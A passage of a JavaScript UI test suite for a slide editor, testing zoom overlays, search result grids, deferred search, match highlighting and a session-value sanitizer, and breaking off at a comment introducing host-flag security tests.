      _hooks().injectBlocks([{ type: "svg", markup: '<svg viewBox="0 0 100 40" xmlns="http://www.w3.org/2000/svg"><text x="5" y="25" fill="#f8fafc">zqxzoom</text></svg>' }], { bg: "", bgGradient: "linear-gradient(135deg, #0f172a, #1e293b)" });
      await _wait(300);
      const z = await _waitFor(() => _$("[data-vela-zoomable]"), 2000).catch(() => { throw new Error("no zoomable block"); });
      const badge = z.querySelector("[data-zoom-badge]");
      badge.focus();
      badge.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", bubbles: true, cancelable: true }));
      const ov = await _waitFor(() => _$("[data-vela-zoom]"), 2000).catch(() => { throw new Error("the badge did not open the zoom"); });
      const cs = getComputedStyle(ov);
      if (!/^rgb\((\d+), (\d+), (\d+)\)$/.test(cs.backgroundColor)) throw new Error("overlay color is not opaque: " + cs.backgroundColor);
      const m = cs.backgroundColor.match(/\d+/g).map(Number);
      if (0.299 * m[0] + 0.587 * m[1] + 0.114 * m[2] > 128) throw new Error("a dark slide got a light overlay: " + cs.backgroundColor);
      _key("Escape");
      await _waitFor(() => !_$("[data-vela-zoom]"), 2000).catch(() => { throw new Error("Esc did not close the zoom"); });
      if (document.activeElement !== badge) throw new Error("focus did not return to the badge");
    } finally { if (_$("[data-vela-zoom]")) { _key("Escape"); await _wait(200); } await _mrdUndoTo(past); await _selectFirstModule(); }
  }},
  { name: "ZB4: a slide with no color of its own gets the canvas color behind it; a mouse open leaves focus alone", fn: async () => {
    const past = _hooks().getHistoryCounts().past;
    try {
      await _exitFullscreen(); await _selectFirstModule();
      _hooks().injectBlocks([{ type: "svg", markup: '<svg viewBox="0 0 100 40" xmlns="http://www.w3.org/2000/svg"><text x="5" y="25" fill="{{color}}">zqxzoom</text></svg>' }], { bg: "", bgGradient: "" });
      await _wait(300);
      const z = await _waitFor(() => _$("[data-vela-zoomable]"), 2000).catch(() => { throw new Error("no zoomable block"); });
      const root = z.closest("[data-vela-slide-content]");
      let want = "";
      for (let n = root && root.parentElement; n && !want; n = n.parentElement) { const c = getComputedStyle(n).backgroundColor; if (/^rgb\(\d+, \d+, \d+\)$/.test(c)) want = c; }
      const badge = z.querySelector("[data-zoom-badge]");
      document.activeElement?.blur?.();
      _click(badge);
      const ov = await _waitFor(() => _$("[data-vela-zoom]"), 2000).catch(() => { throw new Error("the badge did not open the zoom"); });
      const got = getComputedStyle(ov).backgroundColor;
      if (want && got !== want) throw new Error("overlay " + got + ", canvas behind the slide " + want);
      _key("Escape");
      await _waitFor(() => !_$("[data-vela-zoom]"), 2000);
      if (document.activeElement === badge) throw new Error("a mouse open put focus on the badge (Space would reopen the zoom)");
    } finally { if (_$("[data-vela-zoom]")) { _key("Escape"); await _wait(200); } await _mrdUndoTo(past); await _selectFirstModule(); }
  }},
  { name: "ZB2: a see-through slide background never gives a see-through overlay; the hint color is fixed", fn: async () => {
    const past = _hooks().getHistoryCounts().past;
    try {
      await _exitFullscreen(); await _selectFirstModule();
      _hooks().injectBlocks([{ type: "svg", markup: '<svg viewBox="0 0 100 40" xmlns="http://www.w3.org/2000/svg"><text x="5" y="25" fill="{{color}}">zqxzoom</text></svg>' }], { bg: "rgba(255,255,255,0.01)", bgGradient: "" });
      await _wait(300);
      const z = await _waitFor(() => _$("[data-vela-zoomable]"), 2000).catch(() => { throw new Error("no zoomable block"); });
      _click(z.querySelector("[data-zoom-badge]"));
      const ov = await _waitFor(() => _$("[data-vela-zoom]"), 2000).catch(() => { throw new Error("the badge did not open the zoom"); });
      const bg = getComputedStyle(ov).backgroundColor;
      if (!/^rgb\(\d+, \d+, \d+\)$/.test(bg)) throw new Error("overlay background is not opaque: " + bg);
      const hint = Array.from(ov.querySelectorAll("div")).find((d) => d.textContent === "ESC or click to close");
      if (!hint || !/^rgb\(\d+, \d+, \d+\)$/.test(getComputedStyle(hint).color)) throw new Error("the hint color is not an opaque fixed color");
      _key("Escape");
      await _waitFor(() => !_$("[data-vela-zoom]"), 2000);
    } finally { if (_$("[data-vela-zoom]")) { _key("Escape"); await _wait(200); } await _mrdUndoTo(past); await _selectFirstModule(); }
  }},
  { name: "ZB5: a half-transparent dark slide tints the overlay darker than the canvas, still opaque", fn: async () => {
    const past = _hooks().getHistoryCounts().past;
    try {
      await _exitFullscreen(); await _selectFirstModule();
      _hooks().injectBlocks([{ type: "svg", markup: '<svg viewBox="0 0 100 40" xmlns="http://www.w3.org/2000/svg"><text x="5" y="25" fill="{{color}}">zqxzoom</text></svg>' }], { bg: "rgba(0,0,0,0.5)", bgGradient: "" });
      await _wait(300);
      const z = await _waitFor(() => _$("[data-vela-zoomable]"), 2000).catch(() => { throw new Error("no zoomable block"); });
      const root = z.closest("[data-vela-slide-content]");
      let canvas = null;
      for (let n = root && root.parentElement; n && !canvas; n = n.parentElement) { const c = getComputedStyle(n).backgroundColor; if (/^rgb\(\d+, \d+, \d+\)$/.test(c)) canvas = c.match(/\d+/g).map(Number); }
      _click(z.querySelector("[data-zoom-badge]"));
      const ov = await _waitFor(() => _$("[data-vela-zoom]"), 2000).catch(() => { throw new Error("the badge did not open the zoom"); });
      const bg = getComputedStyle(ov).backgroundColor;
      if (!/^rgb\(\d+, \d+, \d+\)$/.test(bg)) throw new Error("overlay background is not opaque: " + bg);
      const m = bg.match(/\d+/g).map(Number);
      if (!canvas) throw new Error("no opaque canvas color found");
      for (let k = 0; k < 3; k++) if (m[k] > Math.round(canvas[k] * 0.5) + 1) throw new Error("overlay " + bg + " lost the slide tint (canvas " + canvas.join(",") + ")"); // the slide color may be painted on nested layers, so darker than one 50% layer is fine
      _key("Escape");
      await _waitFor(() => !_$("[data-vela-zoom]"), 2000);
    } finally { if (_$("[data-vela-zoom]")) { _key("Escape"); await _wait(200); } await _mrdUndoTo(past); await _selectFirstModule(); }
  }},
  { name: "ZB7: an image on a see-through layer between the block and the slide never becomes the overlay image", fn: async () => {
    const past = _hooks().getHistoryCounts().past;
    let strayEl = null, strayPrev = "";
    try {
      await _exitFullscreen(); await _selectFirstModule();
      _hooks().injectBlocks([{ type: "svg", markup: '<svg viewBox="0 0 100 40" xmlns="http://www.w3.org/2000/svg"><text x="5" y="25" fill="{{color}}">zqxzoom</text></svg>' }], { bg: "rgba(0,0,0,0.5)", bgGradient: "" });
      await _wait(300);
      const z = await _waitFor(() => _$("[data-vela-zoomable]"), 2000).catch(() => { throw new Error("no zoomable block"); });
      strayEl = z.parentElement; strayPrev = strayEl.style.backgroundImage;
      strayEl.style.backgroundImage = "linear-gradient(red, red)";
      _click(z.querySelector("[data-zoom-badge]"));
      const ov = await _waitFor(() => _$("[data-vela-zoom]"), 2000).catch(() => { throw new Error("the badge did not open the zoom"); });
      const cs = getComputedStyle(ov);
      if (cs.backgroundImage !== "none") throw new Error("a stray inner image became the overlay image: " + cs.backgroundImage);
      if (cs.backgroundColor === "rgb(6, 10, 20)") throw new Error("overlay fell back to the default dark base");
      _key("Escape");
      await _waitFor(() => !_$("[data-vela-zoom]"), 2000);
    } finally { if (strayEl) strayEl.style.backgroundImage = strayPrev; if (_$("[data-vela-zoom]")) { _key("Escape"); await _wait(200); } await _mrdUndoTo(past); await _selectFirstModule(); }
  }},
  { name: "ZB6: after an arrow step between zooms, Esc returns focus to a badge (keyboard open)", fn: async () => {
    const past = _hooks().getHistoryCounts().past;
    try {
      await _exitFullscreen(); await _selectFirstModule();
      await _mrdInject([{ type: "image", src: _rfiSrc(320, 200, 0) }, { type: "image", src: _rfiSrc(200, 320, 1) }], { imageCols: undefined }, (v) => _tlLoaded(v) === 2 ? v : null);
      await _mrdFrame();
      await _wait(300);
      const zs = await _waitFor(() => { const l = _$$("[data-vela-zoomable]").filter((z) => z.getBoundingClientRect().width > 0); return l.length >= 2 ? l : null; }, 2000).catch(() => { throw new Error("need two zoomable blocks"); });
      const badge = zs[0].querySelector("[data-zoom-badge]");
      badge.focus();
      badge.dispatchEvent(new KeyboardEvent("keydown", { key: "Enter", bubbles: true, cancelable: true }));
      const ov = await _waitFor(() => _$("[data-vela-zoom]"), 2000).catch(() => { throw new Error("the badge did not open the zoom"); });
      await _wait(100);
      _key("ArrowRight");
      await _wait(300);
      if (!_$("[data-vela-zoom]")) throw new Error("the arrow key did not open the next zoom (zoomables " + zs.length + ", widths " + zs.map((z) => Math.round(z.getBoundingClientRect().width)).join("/") + ", active " + (document.activeElement && document.activeElement.tagName) + ")");
      _key("Escape");
      await _waitFor(() => !_$("[data-vela-zoom]"), 2000).catch(() => { throw new Error("Esc did not close the zoom"); });
      if (document.activeElement !== zs[1].querySelector("[data-zoom-badge]")) throw new Error("focus did not return to the badge of the block that was zoomed last");
    } finally { if (_$("[data-vela-zoom]")) { _key("Escape"); await _wait(200); } await _mrdUndoTo(past); await _selectFirstModule(); }
  }},
]);

// v13.98 editor search result grid: matched slides as previews in place of the canvas.
const _esgGrid = () => _$("[data-testid='editor-search-grid']");
const _esgCards = () => _$$("[data-testid='editor-search-card']");
uiSuite("editor-search-grid", [
  { name: "ESG1: a query shows a preview grid with one card per result, highlighted hits, readable text", fn: async () => {
    try {
      await _esStart();
      await _esType("the");
      await _waitFor(() => _esgGrid(), 1500).catch(() => { throw new Error("no result grid"); });
      const rows = _esRows().length;
      if (!rows) throw new Error("no results for the test query");
      if (_esgCards().length !== Math.min(rows, SEARCH_GRID_PAGE)) throw new Error(`cards ${_esgCards().length} vs rows ${rows}`);
      if (!_esgCards()[0].querySelector("[data-testid='search-hit']")) throw new Error("no highlighted hit on a card");
      if (_esgGrid().querySelector("[data-zoom-badge]")) throw new Error("a zoom badge shows inside a result card");
      if (parseFloat(getComputedStyle(_esgCards()[0].querySelector("div:last-child")).fontSize) < 13) throw new Error("card text under 13 px");
    } finally { await _esEnd(); }
  }},
  { name: "ESG2: Enter opens the slide and shows the canvas; the Grid button brings the grid back; Esc clears", fn: async () => {
    try {
      await _esStart();
      await _esType("the");
      await _waitFor(() => _esgGrid(), 1500).catch(() => { throw new Error("no result grid"); });
      _key("Enter");
      await _waitFor(() => !_esgGrid(), 1500).catch(() => { throw new Error("grid still shown after Enter"); });
      const t = _$("[data-testid='editor-search-grid-toggle']");
      if (!t) throw new Error("no Grid button");
      _click(t);
      await _waitFor(() => _esgGrid(), 1500).catch(() => { throw new Error("Grid button did not show the grid"); });
      _esPress("Escape");
      await _waitFor(() => !_esgGrid(), 1500).catch(() => { throw new Error("grid still shown after Escape"); });
    } finally { await _esEnd(); }
  }},
  { name: "ESG5: F starts Present while the grid shows; the canvas is shown after Present", fn: async () => {
    try {
      await _esStart();
      await _esType("the");
      await _waitFor(() => _esgGrid(), 1500).catch(() => { throw new Error("no result grid"); });
      document.activeElement?.blur?.();
      _esPress("f");
      await _waitFor(() => !_$("header"), 2000).catch(() => { throw new Error("F did not start Present"); });
      await _exitFullscreen();
      await _waitFor(() => _$("header"), 2000).catch(() => { throw new Error("Present did not end"); });
      if (_esgGrid()) throw new Error("grid shown after Present instead of the presented slide");
    } finally { await _exitFullscreen(); await _esEnd(); }
  }},
  { name: "ESG4: a card click opens that slide and shows the canvas; the Gallery view hides the grid", fn: async () => {
    try {
      await _esStart();
      await _esType("the");
      await _waitFor(() => _esgGrid(), 1500).catch(() => { throw new Error("no result grid"); });
      _click(_$("[data-testid='view-switch-gallery']"));
      await _waitFor(() => !_esgGrid() && _$("[data-testid='gallery-close']"), 1500).catch(() => { throw new Error("grid still covers the gallery view"); });
      _click(_$("[data-testid='gallery-close']"));
      await _waitFor(() => _esgGrid(), 1500).catch(() => { throw new Error("grid did not return after the gallery"); });
      _click(_esgCards()[1]);
      await _waitFor(() => !_esgGrid(), 1500).catch(() => { throw new Error("grid still shown after a card click"); });
    } finally { await _esEnd(); }
  }},
  { name: "ESG6: arrowing past the first page adds a card; arrowing back up keeps it", fn: async () => {
    try {
      await _esStart();
      await _esType("e");
      await _waitFor(() => _esgGrid(), 1500).catch(() => { throw new Error("no result grid"); });
      const total = _esRows().length;
      if (total <= SEARCH_GRID_PAGE) return; // the demo deck gives fewer results: nothing to page
      for (let i = 0; i < SEARCH_GRID_PAGE; i++) { _key("ArrowDown"); await _wait(40); }
      const n = _esgCards().length;
      if (n <= SEARCH_GRID_PAGE) throw new Error("no card added past the first page");
      _key("ArrowUp"); await _wait(80);
      if (_esgCards().length !== n) throw new Error("cards dropped after ArrowUp");
    } finally { await _esEnd(); }
  }},
  { name: "ESG3: slide keys do not act on the hidden canvas while the grid shows", fn: async () => {
    const mark = _esPast();
    try {
      await _esStart();
      await _esType("the");
      await _waitFor(() => _esgGrid(), 1500).catch(() => { throw new Error("no result grid"); });
      const slide0 = JSON.stringify(_hooks().getCurrentSlideForTest()), n0 = _esRows().length, past0 = _esPast();
      document.activeElement?.blur?.();
      _esPress("Delete"); _esPress("ArrowRight");
      await _wait(250);
      if (!_esgGrid()) throw new Error("grid closed");
      if (_esPast() !== past0) throw new Error("a slide key made an undo step on the hidden canvas");
      if (JSON.stringify(_hooks().getCurrentSlideForTest()) !== slide0) throw new Error("a slide key moved or changed the hidden slide");
      if (_esRows().length !== n0) throw new Error("result count changed");
    } finally { await _esEnd(mark); }
  }},
]);
// The editor result list follows a deferred query (React.useDeferredValue).
// While it lags the field: no "No matches" / "0 / 0" flash, and an Enter
// typed in the same tick opens the CURRENT query's top result.
uiSuite("editor-search-deferred", [
  { name: "ESD1: no 'No matches' or '0 / 0' flash on the first keystroke of a matching query", fn: async () => {
    let obs = null;
    try {
      await _esStart();
      const seen = [];
      const check = () => {
        if (_$("[data-testid='editor-search-no-matches']")) seen.push("no-matches");
        const c = _esCount(); if (c && c.startsWith("0 / 0")) seen.push("count " + c);
      };
      obs = new MutationObserver(check);
      obs.observe(document.body, { subtree: true, childList: true, characterData: true });
      _type(_esInput(), "e"); check(); // one keystroke; "e" matches the demo deck
      await _waitFor(() => _esRows().length > 0, 2000).catch(() => { throw new Error("no rows for 'e'"); });
      await _wait(100);
      if (seen.length) throw new Error("flashed while the list caught up: " + [...new Set(seen)].join(", "));
    } finally { obs?.disconnect(); await _esEnd(null); }
  }},
  { name: "ESD2: Enter in the same tick as the last keystroke opens the current query's top result", fn: async () => {
    let past = null;
    try {
      await _esStart();
      past = _esPast();
      _hooks().injectBlocks([_seH("zqxdq alpha")]); await _wait(150);
      const s0 = _pdSel();
      _key("ArrowRight"); await _wait(150);
      _hooks().injectBlocks([_seH("zqxdqzz beta")]); await _wait(150);
      const s1 = _pdSel();
      _key("ArrowLeft"); await _wait(150);
      _type(_esInput(), "zqxdq");
      await _waitFor(() => _esRows().length === 2, 1500).catch(() => { throw new Error("no 2 rows for zqxdq"); });
      if (!_pdSame(_pdSel(), s0)) throw new Error("setup: not on the first slide");
      // Same tick: the deferred list still shows "zqxdq" (top row = slide 0).
      _type(_esInput(), "zqxdqz"); _type(_esInput(), "zqxdqzz"); _key("Enter");
      await _waitFor(() => _pdSame(_pdSel(), s1), 1500).catch(() => { throw new Error("Enter opened a stale row, not the zqxdqzz slide"); });
    } finally { await _esEnd(past); }
  }},
  { name: "ESD3: a click on a row while the list is pending opens the clicked row", fn: async () => {
    let past = null;
    try {
      await _esStart();
      past = _esPast();
      _hooks().injectBlocks([_seH("zqxdq alpha")]); await _wait(150);
      const s0 = _pdSel();
      _key("ArrowRight"); await _wait(150);
      _hooks().injectBlocks([_seH("zqxdqzz beta")]); await _wait(150);
      const s1 = _pdSel();
      _type(_esInput(), "zqxdq");
      await _waitFor(() => _esRows().length === 2, 1500).catch(() => { throw new Error("no 2 rows for zqxdq"); });
      if (!_pdSame(_pdSel(), s1)) throw new Error("setup: not on the second slide");
      const row0 = _esRows()[0];
      if (!(row0.textContent || "").includes("alpha")) throw new Error("setup: first row is not the alpha slide");
      // Same tick: the field says "zqxdqzz" (top result = beta) while the list
      // still shows "zqxdq"; the user clicks the alpha row they see.
      _type(_esInput(), "zqxdqzz"); row0.click();
      await _waitFor(() => _pdSame(_pdSel(), s0), 1500).catch(() => { throw new Error("the click did not open the clicked (alpha) row"); });
    } finally { await _esEnd(past); }
  }},
]);
// The result grids (editor and Present) are fed by the search engine: they
// show the ranked results with accent folding, highlight the original text,
// and a card clicked while the list is pending opens that card.
const _sgePrep = async () => {
  const past = _esPast();
  _hooks().injectBlocks([_seH("Código zqxsgefonte")]); await _wait(150);
  const s0 = _pdSel();
  _key("ArrowRight"); await _wait(150);
  _hooks().injectBlocks([_seH("zqxsgefonte com codigo")]); await _wait(150);
  const s1 = _pdSel();
  _key("ArrowLeft"); await _wait(150);
  return { past, s0, s1 };
};
const _sgeCardText = (c) => (c.textContent || "").replace(/\s+/g, " ");
uiSuite("search-grid-engine", [
  { name: "SGE1: editor grid: 'codigo zqxsgefonte' finds 'Código' first (phrase), cards in list order, hit on the accented original", fn: async () => {
    let p = null;
    try {
      await _esStart();
      p = await _sgePrep();
      await _esType("codigo zqxsgefonte");
      await _waitFor(() => _esgGrid() && _esgCards().length === 2, 1500).catch(() => { throw new Error("expected 2 grid cards, got " + _esgCards().length); });
      const cards = _esgCards().map(_sgeCardText), rows = _esRows().map(_sgeCardText);
      if (!/Código zqxsgefonte/.test(cards[0])) throw new Error("first card is not the phrase slide: " + cards[0]);
      if (!/com codigo/.test(cards[1])) throw new Error("second card is not the spread slide: " + cards[1]);
      if (!/Código/.test(rows[0]) || !/com codigo/.test(rows[1])) throw new Error("grid order differs from the list order");
      const hits = [..._esgCards()[0].querySelectorAll("[data-testid='search-hit']")].map((h) => h.textContent);
      if (!hits.includes("Código")) throw new Error("no hit on the accented original in the card: " + JSON.stringify(hits));
    } finally { await _esEnd(p && p.past); }
  }},
  { name: "SGE2: Present grid: the same query, the same order, the accented hit", fn: async () => {
    let p = null;
    try {
      await _esStart();
      p = await _sgePrep();
      await _pdEnterPresent();
      await _psnOpen("codigo zqxsgefonte");
      const cards = () => _$$("[data-testid='present-search-card']");
      await _waitFor(() => _$("[data-testid='present-search-grid']") && cards().length === 2, 1500).catch(() => { throw new Error("expected 2 Present grid cards, got " + cards().length); });
      if (!/Código zqxsgefonte/.test(_sgeCardText(cards()[0]))) throw new Error("first Present card is not the phrase slide");
      const hits = [...cards()[0].querySelectorAll("[data-testid='search-hit']")].map((h) => h.textContent);
      if (!hits.includes("Código")) throw new Error("no accented hit on the Present card: " + JSON.stringify(hits));
    } finally { await _exitFullscreen(); await _esEnd(p && p.past); }
  }},
  { name: "SGE3: a grid card clicked while the list is pending opens that card", fn: async () => {
    let p = null;
    try {
      await _esStart();
      p = await _sgePrep();
      await _esType("codigo zqxsgefonte");
      await _waitFor(() => _esgGrid() && _esgCards().length === 2, 1500).catch(() => { throw new Error("no 2 grid cards"); });
      const card1 = _esgCards()[1];
      // Same tick: the field changes (the list is still the old query), then the user clicks the card they see.
      _type(_esInput(), "codigo zqxsgefontezz"); card1.click();
      await _waitFor(() => _pdSame(_pdSel(), p.s1), 1500).catch(() => { throw new Error("the card click did not open the clicked slide"); });
    } finally { await _esEnd(p && p.past); }
  }},
]);
uiSuite("editor-search-flash", [
  { name: "ESF1: Enter on a block match outlines that block; the outline goes within 2.5 s; no undo step, no deck change", fn: async () => {
    let p = null;
    try {
      await _esStart();
      p = await _esfPrep();
      const mark = _esPast(), fut = _hooks().getHistoryCounts().future;
      const epoch0 = _hooks().getDeckStateForTest().epoch;
      _key("ArrowLeft"); await _wait(150);
      const slide0 = JSON.stringify(_hooks().getCurrentSlideForTest());
      _key("ArrowRight"); await _wait(150); document.activeElement?.blur?.();
      await _esfOpen("zqxflblk", p.s0);
      const f = await _waitFor(() => _esfFlashed().length === 1 && _esfFlashed()[0], 400).catch(() => { throw new Error("no outline within 400 ms"); });
      if (!(f.textContent || "").includes("second zqxflblk")) throw new Error("outline on the wrong block: " + f.textContent);
      if (f.getAttribute("data-block-type") !== "text") throw new Error("outline not on a top-level block wrapper");
      const ov = f.querySelector("[data-testid='search-flash']");
      if (!ov || getComputedStyle(ov).pointerEvents !== "none") throw new Error("outline overlay missing or blocks clicks");
      await _waitFor(() => _esfFlashed().length === 0 && !_$("[data-testid='search-flash']"), 2500).catch(() => { throw new Error("outline still shown after 2.5 s"); });
      if (_esPast() !== mark || _hooks().getHistoryCounts().future !== fut) throw new Error("the flash made an undo step");
      if (JSON.stringify(_hooks().getCurrentSlideForTest()) !== slide0) throw new Error("the flash changed the slide");
      if (_hooks().getDeckStateForTest().epoch !== epoch0) throw new Error("the flash changed the deck epoch");
    } finally { await _esEnd(p && p.past); }
  }},
  { name: "ESF2: a title match gives no outline", fn: async () => {
    let p = null;
    try {
      await _esStart();
      p = await _esfPrep();
      await _esfOpen("zqxfltitle", p.s0);
      await _wait(400);
      if (_esfFlashed().length || _$("[data-testid='search-flash']")) throw new Error("a title match outlined a block");
    } finally { await _esEnd(p && p.past); }
  }},
  { name: "ESF3: a right-column match on a cols slide outlines that column block", fn: async () => {
    let p = null;
    try {
      await _esStart();
      p = await _esfPrep();
      _key("ArrowLeft"); await _wait(150); document.activeElement?.blur?.();
      await _esfOpen("zqxflright", p.s1);
      const f = await _waitFor(() => _esfFlashed().length === 1 && _esfFlashed()[0], 400).catch(() => { throw new Error("no outline on the column block"); });
      if (!(f.textContent || "").includes("right zqxflright")) throw new Error("outline on the wrong block: " + f.textContent);
      if (!f.closest("[data-cols-side='right']")) throw new Error("outlined block is not in the right column");
    } finally { await _esEnd(p && p.past); }
  }},
  { name: "ESF4: a second result within 1.5 s moves the outline; the old one clears", fn: async () => {
    let p = null;
    try {
      await _esStart();
      p = await _esfPrep();
      await _esfOpen("zqxflblk", p.s0);
      await _waitFor(() => _esfFlashed().length === 1, 400).catch(() => { throw new Error("no first outline"); });
      await _esfOpen("zqxflleft", p.s1);
      const f = await _waitFor(() => _esfFlashed().length === 1 && (_esfFlashed()[0].textContent || "").includes("left zqxflleft") && _esfFlashed()[0], 400).catch(() => { throw new Error("outline did not move: " + _esfFlashed().map((e) => e.textContent).join(" | ")); });
      if (!f.closest("[data-cols-side='left']")) throw new Error("second outline not in the left column");
      if (_$$("[data-testid='search-flash']").length !== 1) throw new Error("more than one outline");
      await _waitFor(() => _esfFlashed().length === 0, 2500).catch(() => { throw new Error("second outline did not clear"); });
    } finally { await _esEnd(p && p.past); }
  }},
  { name: "ESF5: entering Present clears the outline; it does not come back on exit", fn: async () => {
    let p = null;
    try {
      await _esStart();
      p = await _esfPrep();
      await _esfOpen("zqxflblk", p.s0);
      await _waitFor(() => _esfFlashed().length === 1, 400).catch(() => { throw new Error("no outline"); });
      await _pdEnterPresent();
      if (_esfFlashed().length || _$("[data-testid='search-flash']")) throw new Error("outline shown in Present");
      await _exitFullscreen();
      await _wait(100);
      if (_esfFlashed().length || _$("[data-testid='search-flash']")) throw new Error("outline came back after Present");
    } finally { await _esEnd(p && p.past); }
  }},
  // Review F6: split layouts render the image in its own column; the outline
  // must still land on the text block that holds the match.
  { name: "ESF6: a block match on an image-right and an image-left slide outlines that block", fn: async () => {
    const past = _esPast();
    const png = "data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==";
    try {
      await _esStart();
      const s0 = _pdSel();
      for (const layout of ["image-right", "image-left"]) {
        await _esClear();
        _hooks().injectBlocks([_seH("Split head"), { type: "image", src: png }, { type: "text", text: "split zqxflsplit body" }], { layout });
        await _wait(150); document.activeElement?.blur?.();
        await _esfOpen("zqxflsplit", s0);
        const f = await _waitFor(() => _esfFlashed().length === 1 && _esfFlashed()[0], 400).catch(() => { throw new Error(`${layout}: no outline`); });
        if (!(f.textContent || "").includes("split zqxflsplit body")) throw new Error(`${layout}: outline on the wrong block: ` + f.textContent);
        if (f.getAttribute("data-block-type") !== "text") throw new Error(`${layout}: outline not on the text block`);
        await _waitFor(() => _esfFlashed().length === 0, 2500).catch(() => { throw new Error(`${layout}: outline still shown after 2.5 s`); });
      }
    } finally { await _esEnd(past); }
  }},
], { setup: _selectFirstModule });

// ━━━ Session end (v13.80): sanitizer, pace math, deck ingress ━━━━━━━
const _SS_T0 = 1700000000000;
const _ssEq = (got, want, what) => { const g = JSON.stringify(got), w = JSON.stringify(want); if (g !== w) throw new Error(`${what}: got ${g}, want ${w}`); };
const _ssNoNaN = (o, what) => { for (const [k, v] of Object.entries(o || {})) if (typeof v === "number" && !Number.isFinite(v)) throw new Error(`${what}: ${k} = ${v}`); };
const _ssSeq = (durs) => durs.map((d, i) => ({ s: { duration: d }, num: i + 1, itemId: "m", rawIdx: i }));
const _ssSes = (lenSec) => ({ start: _SS_T0, end: _SS_T0 + lenSec * 1000 });

uiSuite("session-sanitizer", [
  { name: "SS1: valid sessions are accepted as fresh 2-key objects; extra keys are dropped", fn: async () => {
    _ssEq(sanitizeSession({ start: _SS_T0, end: _SS_T0 + 60000 }), { start: _SS_T0, end: _SS_T0 + 60000 }, "1 min");
    _ssEq(sanitizeSession({ start: _SS_T0, end: _SS_T0 + 86400000 }), { start: _SS_T0, end: _SS_T0 + 86400000 }, "24 h");
    const raw = { start: _SS_T0, end: _SS_T0 + 600000, x: 1, _private: true, style: "color:red" };
    const out = sanitizeSession(raw);
    _ssEq(Object.keys(out), ["start", "end"], "keys");
    if (out === raw) throw new Error("result is the raw object, not a fresh one");
    _ssEq(sanitizeSession({ start: SESSION_EPOCH_MIN, end: SESSION_EPOCH_MIN + 60000 }), { start: SESSION_EPOCH_MIN, end: SESSION_EPOCH_MIN + 60000 }, "epoch min");
    _ssEq(sanitizeSession({ start: SESSION_EPOCH_MAX - 60000, end: SESSION_EPOCH_MAX }), { start: SESSION_EPOCH_MAX - 60000, end: SESSION_EPOCH_MAX }, "epoch max");
  }},
  { name: "SS2: every malformed value is rejected (null, never coerced)", fn: async () => {
    const T = _SS_T0, E = T + 600000;
    const bad = [
      ["null", null], ["undefined", undefined], ["array", [T, E]], ["array with props", Object.assign([], { start: T, end: E })],
      ["string", "x"], ["number", 5], ["true", true], ["function", Object.assign(() => 0, { start: T, end: E })], ["{}", {}],
      ["missing end", { start: T }], ["missing start", { end: E }],
      ["numeric string start", { start: String(T), end: E }], ["numeric string end", { start: T, end: String(E) }],
      ["bool start", { start: true, end: E }], ["float start", { start: T + 0.5, end: E }], ["float end", { start: T, end: E + 0.5 }],
      ["NaN", { start: NaN, end: E }], ["Infinity end", { start: T, end: Infinity }], ["-Infinity start", { start: -Infinity, end: E }],
      ["1e300", { start: T, end: 1e300 }], ["negative", { start: -1, end: E }], ["unsafe integer", { start: T, end: 2 ** 53 }],
      ["Number object", { start: new Number(T), end: E }], ["null start", { start: null, end: E }],
      ["end == start", { start: T, end: T }], ["end < start", { start: E, end: T }],
      ["length 59999", { start: T, end: T + 59999 }], ["length 86400001", { start: T, end: T + 86400001 }],
      ["start before 2000", { start: SESSION_EPOCH_MIN - 1, end: SESSION_EPOCH_MIN + 60000 }],
      ["end after 2100", { start: SESSION_EPOCH_MAX - 60000, end: SESSION_EPOCH_MAX + 1 }],
      ["inherited start/end", Object.create({ start: T, end: E })],
      ["inherited end only", Object.assign(Object.create({ end: E }), { start: T })],
    ];
    for (const [label, v] of bad) { const r = sanitizeSession(v); if (r !== null) throw new Error(`${label} accepted: ${JSON.stringify(r)}`); }
  }},
  { name: "SS3: getters are read once; the checked value is the stored value", fn: async () => {
    let rs = 0, re = 0;
    const g = {};
    Object.defineProperty(g, "start", { enumerable: true, get: () => (++rs === 1 ? _SS_T0 : "x") });
    Object.defineProperty(g, "end", { enumerable: true, get: () => (++re === 1 ? _SS_T0 + 60000 : 1e300) });
    const out = sanitizeSession(g);
    if (rs !== 1 || re !== 1) throw new Error(`getter reads: start ${rs}, end ${re}`);
    _ssEq(out, { start: _SS_T0, end: _SS_T0 + 60000 }, "getter result");
    let n = 0;
    const h = {};
    Object.defineProperty(h, "start", { get: () => (++n === 1 ? "1700000000000" : _SS_T0) });
    Object.defineProperty(h, "end", { get: () => _SS_T0 + 60000 });
    if (sanitizeSession(h) !== null) throw new Error("getter that first returns a string was accepted");
  }},
  { name: "SS4: liveSession treats a session as not set from end + 3 h + 1 ms", fn: async () => {
    const s = _ssSes(600);
    if (!liveSession(s, s.start - 86400000)) throw new Error("future session not live");
    if (!liveSession(s, s.end + SESSION_STALE_MS)) throw new Error("end + 3 h not live");
    if (liveSession(s, s.end + SESSION_STALE_MS + 1) !== null) throw new Error("end + 3 h + 1 ms still live");
    if (liveSession({ start: "x", end: 1 }, s.start) !== null) throw new Error("invalid session live");
    if (liveSession(s, NaN) !== null) throw new Error("NaN now gave a live session");
  }},
  { name: "SS5: SET_SESSION re-sanitizes; invalid and unchanged values return the same state", fn: async () => {
    const st = { ...init, session: null };
    const valid = { start: _SS_T0, end: _SS_T0 + 600000, evil: 1 };
    const s1 = innerReducer(st, { type: "SET_SESSION", session: valid });
    _ssEq(s1.session, { start: _SS_T0, end: _SS_T0 + 600000 }, "set");
    if (innerReducer(s1, { type: "SET_SESSION", session: { start: "1", end: 2 } }) !== s1) throw new Error("invalid payload changed state");
    if (innerReducer(s1, { type: "SET_SESSION", session: { start: _SS_T0, end: _SS_T0 + 600000 } }) !== s1) throw new Error("unchanged payload changed state");
    if (innerReducer(st, { type: "SET_SESSION", session: null }) !== st) throw new Error("null on null changed state");
    const s2 = innerReducer(s1, { type: "SET_SESSION", session: null });
    if (s2.session !== null) throw new Error("null did not clear");
  }},
]);

// ━━━ Host flags (v13.91): typed reads, real DOM ━━━━━━━━━━━━━━━━━━━━
// SECURITY: a host-published window value counts only when it has the exact
// expected type. This suite puts SVG elements into the real document, WITHOUT
// the sanitizer so the read layer is tested alone, and checks that page content
// cannot stand in for a host flag. Names the host already set are skipped: a
// real property wins the lookup. An empty own property (left by an earlier
